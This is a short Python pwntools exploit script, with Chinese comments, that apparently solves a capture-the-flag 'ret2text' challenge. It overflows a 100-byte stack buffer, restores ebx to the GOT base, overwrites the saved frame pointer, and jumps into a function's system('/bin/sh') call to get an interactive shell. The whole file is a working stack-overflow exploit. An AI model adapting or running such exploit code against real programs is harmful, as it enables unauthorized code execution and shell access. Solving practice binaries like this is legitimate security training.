#!/usr/bin/env python3
from pwn import *

context.binary = "./ret2text"
context.log_level = "info"

offset    = 108                  # 缓冲 buf 到返回地址的偏移
got_base  = 0x804c000            # secure() 中用于解析 "/bin/sh" 的 ebx 值 (GOT 基址)
target    = 0x804923e            # secure() 内 "lea eax,[ebx-0x1ff5]; push eax; call system" 的起始地址

io = process("./ret2text")
io.recvline()                    # 打印的提示信息

# payload: 填满 buf(100) + 恢复 ebx 为 GOT 基址 + 覆盖 saved ebp + 覆盖返回地址
payload = b"A" * 100 + p32(got_base) + b"B" * 4 + p32(target)
io.sendline(payload)
io.interactive()
